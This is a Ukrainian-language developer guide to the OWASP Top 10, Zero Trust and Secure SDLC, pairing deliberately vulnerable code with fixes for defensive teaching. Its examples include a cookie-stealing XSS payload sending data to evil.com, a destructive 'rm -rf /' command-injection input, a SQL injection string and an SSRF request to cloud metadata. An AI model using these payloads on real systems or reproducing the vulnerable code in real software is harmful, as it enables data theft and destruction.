# InfoSec для розробників — OWASP Top 10, Zero Trust, Secure SDLC

## Metadata
- **Джерело:** proselyte.net/infosec-for-devs
- **Тема:** Application Security, OWASP, Zero Trust, Secure SDLC
- **Дата:** August 2025
- **Рівень:** Middle/Senior

---

## Чому це важливо?

```
Статистика:
• Кількість уразливостей зросла на ~30% за 5 років
• Середній час виявлення breach: 194 дні (IBM 2024)
• Виправлення після релізу коштує в 10-100x дорожче
• 94% додатків мають проблеми з Access Control
```

**Безпека = відповідальність розробника**, не тільки security team.

---

## OWASP Top 10 (2021)

| # | Категорія | Опис |
|---|-----------|------|
| A01 | **Broken Access Control** | Обхід авторизації |
| A02 | **Cryptographic Failures** | Слабка криптографія |
| A03 | **Injection** | SQL, XSS, Command injection |
| A04 | **Insecure Design** | Архітектура без безпеки |
| A05 | **Security Misconfiguration** | Неправильні налаштування |
| A06 | **Vulnerable Components** | Застарілі залежності |
| A07 | **Auth Failures** | Слабка аутентифікація |
| A08 | **Integrity Failures** | CI/CD та software supply chain |
| A09 | **Logging Failures** | Недостатній моніторинг |
| A10 | **SSRF** | Server-Side Request Forgery |

---

## A01: Broken Access Control

**#1 ризик** — виявляється в 94% додатків.

### Типові вразливості

```java
// ❌ IDOR (Insecure Direct Object Reference)
String acctId = request.getParameter("acct");
PreparedStatement pstmt = conn.prepareStatement(
    "SELECT * FROM accounts WHERE account_id = ?"
);
pstmt.setString(1, acctId);
ResultSet rs = pstmt.executeQuery();
// Немає перевірки чи user має доступ до acctId!
```

**Проблеми:**
- Відсутня перевірка прав
- Forceful browsing (прямий доступ до URL)
- Маніпуляція JWT/session
- Неправильний CORS

### Захист

```java
// ✅ Перевірка ownership
String userId = session.getAttribute("userId");
if (!accountService.isOwner(userId, acctId)) {
    response.sendError(403, "Forbidden");
    return;
}

// ✅ Spring Security annotation
@PreAuthorize("hasRole('ADMIN') or #acctId == principal.id")
public Account getAccount(@PathVariable Long acctId) { ... }
```

**Принципи:**
- **Deny by default** — закрито все, крім явно дозволеного
- **Centralized authorization** — один модуль перевірки
- **Minimum privileges** — мінімальні права
- **Log access denials** — логування відмов

---

## A02: Cryptographic Failures

### Типові помилки

| Помилка | Приклад |
|---------|---------|
| **Без шифрування** | Паролі в plain text |
| **Слабкі алгоритми** | MD5, SHA-1 для паролів |
| **Hardcoded keys** | Ключ в коді/репозиторії |
| **InsecureSkipVerify** | Відключена перевірка SSL |
| **Слабкий PRNG** | Math.random() для токенів |

```go
// ❌ НЕБЕЗПЕЧНО
tlsConfig := &tls.Config{
    InsecureSkipVerify: true,  // MitM можливий!
}

// ❌ НЕБЕЗПЕЧНО
token := fmt.Sprintf("%d", rand.Int())  // Передбачуваний

// ✅ БЕЗПЕЧНО
import "crypto/rand"
b := make([]byte, 32)
crypto_rand.Read(b)
token := base64.URLEncoding.EncodeToString(b)
```

### Рекомендації

| Задача | Рішення |
|--------|---------|
| **Паролі** | bcrypt, scrypt, Argon2 (з salt) |
| **Encryption** | AES-256-GCM |
| **Hashing** | SHA-256+ (не для паролів) |
| **TLS** | TLS 1.2+ обов'язково |
| **Keys** | KMS, Vault, не в коді |
| **Random** | SecureRandom (Java), crypto/rand (Go) |

---

## A03: Injection

### SQL Injection

```java
// ❌ Вразливий код
String user = request.getParameter("username");
String query = "SELECT * FROM users WHERE name = '" + user + "'";
// Input: ' OR '1'='1
// Result: SELECT * FROM users WHERE name = '' OR '1'='1'
```

```java
// ✅ Prepared Statement
PreparedStatement pstmt = conn.prepareStatement(
    "SELECT * FROM users WHERE name = ?"
);
pstmt.setString(1, user);
```

```go
// ✅ Go parameterized query
rows, err := db.Query(
    "SELECT * FROM users WHERE name = $1", 
    user
)
```

### XSS (Cross-Site Scripting)

```html
<!-- ❌ Вразливо -->
<div>Welcome, <%= userName %></div>

<!-- Input: <script>document.location='evil.com?c='+document.cookie</script> -->
```

**Захист:**
- Output encoding (автоматичний в template engines)
- Content-Security-Policy header
- HttpOnly cookies

### Command Injection

```java
// ❌ НЕБЕЗПЕЧНО
String filename = request.getParameter("file");
Runtime.getRuntime().exec("cat " + filename);
// Input: file.txt; rm -rf /
```

**Правило:** Ніколи не довіряти user input!

---

## A04: Insecure Design

**Проблема архітектури**, а не коду.

### Ознаки

- Немає threat modeling
- Відсутні контролі (rate limiting, 2FA)
- Бізнес-логіка тільки на клієнті
- Немає сегментації мережі
- Складний і заплутаний дизайн

### Threat Modeling (STRIDE)

| Threat | Опис | Приклад |
|--------|------|---------|
| **S**poofing | Видавати себе за іншого | Fake login page |
| **T**ampering | Зміна даних | Modify price in request |
| **R**epudiation | Заперечення дій | No audit logs |
| **I**nfo Disclosure | Витік даних | Error stack traces |
| **D**enial of Service | Відмова в обслуговуванні | No rate limiting |
| **E**levation | Підвищення привілеїв | Admin bypass |

### Рекомендації

- **Threat modeling** на етапі проектування
- **OWASP ASVS** checklist
- **Security requirements** в документації
- **Secure by default** налаштування
- **Простота** — менше коду, менше багів

---

## A05: Security Misconfiguration

**90% додатків** мають помилки конфігурації.

### Типові проблеми

| Проблема | Приклад |
|----------|---------|
| Debug mode | Stack traces в production |
| Default credentials | admin/admin |
| Directory listing | Видно всі файли |
| Missing headers | No CSP, HSTS |
| Open cloud storage | Public S3 bucket |
| Unnecessary services | phpMyAdmin відкритий |

### Security Headers

```nginx
# Nginx конфігурація
add_header Strict-Transport-Security "max-age=31536000; includeSubDomains" always;
add_header X-Frame-Options "DENY" always;
add_header X-Content-Type-Options "nosniff" always;
add_header Content-Security-Policy "default-src 'self'" always;
add_header X-XSS-Protection "1; mode=block" always;
```

### Hardening Checklist

```
□ Видалити default accounts
□ Вимкнути debug mode
□ Оновити всі компоненти
□ Налаштувати security headers
□ Закрити непотрібні порти
□ Мінімальні права для файлів
□ Вимкнути directory listing
□ Перевірити CORS policy
```

---

## A06: Vulnerable Components

### Проблема

```xml
<!-- Стара залежність з CVE -->
<dependency>
    <groupId>org.apache.logging.log4j</groupId>
    <artifactId>log4j-core</artifactId>
    <version>2.14.1</version> <!-- Log4Shell! -->
</dependency>
```

### Інструменти

| Tool | Призначення |
|------|-------------|
| **OWASP Dependency-Check** | Java, .NET |
| **Snyk** | Multi-language |
| **npm audit** | Node.js |
| **go mod verify** | Go |
| **Dependabot** | GitHub auto-updates |
| **Trivy** | Container scanning |

### CI/CD Integration

```yaml
# GitHub Actions
- name: Dependency Check
  uses: dependency-check/Dependency-Check_Action@main
  with:
    path: '.'
    format: 'HTML'
    
- name: Fail on vulnerabilities
  run: |
    if grep -q "CRITICAL\|HIGH" dependency-check-report.html; then
      exit 1
    fi
```

---

## A07: Authentication Failures

### Слабкі місця

- Слабкі паролі дозволені
- Brute force можливий (немає lockout)
- Credentials в URL
- Session fixation
- Немає MFA для critical operations

### Захист

```java
// Rate limiting для login
@RateLimiter(name = "loginLimiter", fallbackMethod = "loginFallback")
public AuthResponse login(LoginRequest request) {
    // Max 5 attempts per minute per IP
}

// Account lockout
if (failedAttempts >= 5) {
    lockAccount(username, Duration.ofMinutes(15));
}
```

**Checklist:**
- [ ] MFA для admin та sensitive operations
- [ ] Password policy (12+ chars, complexity)
- [ ] Account lockout after N failures
- [ ] Secure session management
- [ ] Password breach check (HaveIBeenPwned API)

---

## A08: Software Integrity Failures

### CI/CD Security

```yaml
# ❌ Небезпечно
- run: curl https://example.com/install.sh | bash

# ✅ Verify checksums
- run: |
    curl -O https://example.com/tool.tar.gz
    echo "expected_sha256 tool.tar.gz" | sha256sum -c -
```

### Supply Chain

- **Signed commits** — GPG підписи
- **Dependency pinning** — фіксовані версії
- **SBOM** — Software Bill of Materials
- **Private registry** — власний artifact repo

---

## A09: Logging & Monitoring Failures

### Що логувати

```java
// Security-relevant events
logger.info("LOGIN_SUCCESS user={} ip={}", username, ip);
logger.warn("LOGIN_FAILURE user={} ip={} reason={}", username, ip, reason);
logger.warn("ACCESS_DENIED user={} resource={}", userId, resource);
logger.error("SUSPICIOUS_ACTIVITY ip={} pattern={}", ip, pattern);
```

### Що НЕ логувати

```
❌ Паролі (навіть хешовані)
❌ Credit card numbers
❌ Personal data (без маскування)
❌ Session tokens
❌ API keys
```

### Monitoring Stack

```
Application → Structured Logs → ELK/Loki → Alerts
                    ↓
              Prometheus Metrics → Grafana
                    ↓
              Distributed Tracing → Jaeger
```

---

## A10: SSRF (Server-Side Request Forgery)

### Проблема

```java
// ❌ Вразливий код
String url = request.getParameter("url");
URL urlObj = new URL(url);
InputStream is = urlObj.openStream();
// Input: http://169.254.169.254/latest/meta-data/
// → Access to AWS metadata!
```

### Захист

```java
// ✅ Whitelist allowed hosts
List<String> allowedHosts = List.of("api.trusted.com", "cdn.trusted.com");
URL urlObj = new URL(url);
if (!allowedHosts.contains(urlObj.getHost())) {
    throw new SecurityException("Host not allowed");
}

// ✅ Block internal IPs
InetAddress addr = InetAddress.getByName(urlObj.getHost());
if (addr.isSiteLocalAddress() || addr.isLoopbackAddress()) {
    throw new SecurityException("Internal IP not allowed");
}
```

---

## Zero Trust Architecture

### Принцип

```
"Never trust, always verify"

Traditional:          Zero Trust:
┌─────────────┐       ┌─────────────┐
│  Trusted    │       │  Untrusted  │
│  Internal   │       │  Everything │
│  Network    │       │  Verify All │
└─────────────┘       └─────────────┘
```

### Компоненти

| Принцип | Реалізація |
|---------|------------|
| **Verify explicitly** | Auth кожного request |
| **Least privilege** | Мінімальні права |
| **Assume breach** | Сегментація, encryption |

### Практична реалізація

```yaml
# Service-to-service authentication
apiVersion: security.istio.io/v1beta1
kind: PeerAuthentication
metadata:
  name: default
spec:
  mtls:
    mode: STRICT  # mTLS обов'язковий
```

```java
// Verify JWT on every request (не тільки login)
@Component
public class JwtAuthFilter extends OncePerRequestFilter {
    @Override
    protected void doFilterInternal(HttpServletRequest request, ...) {
        String token = extractToken(request);
        if (token == null || !jwtService.isValid(token)) {
            response.sendError(401);
            return;
        }
        // Continue with verified identity
    }
}
```

---

## Secure SDLC

```
┌─────────┐   ┌─────────┐   ┌─────────┐   ┌─────────┐   ┌─────────┐
│ Require │ → │ Design  │ → │  Code   │ → │  Test   │ → │ Deploy  │
│ ments   │   │         │   │         │   │         │   │         │
├─────────┤   ├─────────┤   ├─────────┤   ├─────────┤   ├─────────┤
│Security │   │Threat   │   │SAST     │   │DAST     │   │Config   │
│Require- │   │Modeling │   │Code     │   │Pen      │   │Hardening│
│ments    │   │OWASP    │   │Review   │   │Testing  │   │Monitor  │
└─────────┘   └─────────┘   └─────────┘   └─────────┘   └─────────┘
```

### Security Tools by Phase

| Phase | Tools |
|-------|-------|
| **Design** | Threat Dragon, STRIDE |
| **Code** | SonarQube, Semgrep, CodeQL |
| **Build** | Dependency-Check, Trivy |
| **Test** | OWASP ZAP, Burp Suite |
| **Deploy** | Falco, AWS GuardDuty |

---

## Interview Focus 🎯

### Топ питання

1. **Назвіть OWASP Top 10 — хоча б 5**
   - A01: Broken Access Control
   - A02: Cryptographic Failures
   - A03: Injection
   - A05: Security Misconfiguration
   - A06: Vulnerable Components

2. **Як захиститися від SQL Injection?**
   - Prepared Statements
   - Parameterized queries
   - Input validation
   - Least privilege DB user

3. **Що таке Zero Trust?**
   - Never trust, always verify
   - Verify every request
   - Least privilege
   - Assume breach

4. **Як зберігати паролі?**
   - bcrypt/Argon2 з salt
   - Ніколи plain text
   - Ніколи MD5/SHA1

5. **XSS vs CSRF?**
   - XSS: inject script в браузер жертви
   - CSRF: змусити браузер жертви виконати request

---

## Agent Notes 🤖

### Критичні правила

1. **Never trust user input** — валідувати все
2. **Deny by default** — закрито все, крім явно дозволеного
3. **Least privilege** — мінімальні права
4. **Defense in depth** — багато шарів захисту
5. **Fail securely** — при помилці — безпечний стан

### Зв'язок з іншими темами

- **JWT** — authentication mechanism
- **API Gateway** — centralized security
- **Microservices** — service-to-service auth
- **CI/CD** — security automation
- **Kubernetes** — network policies, secrets
- **Logging** — security monitoring
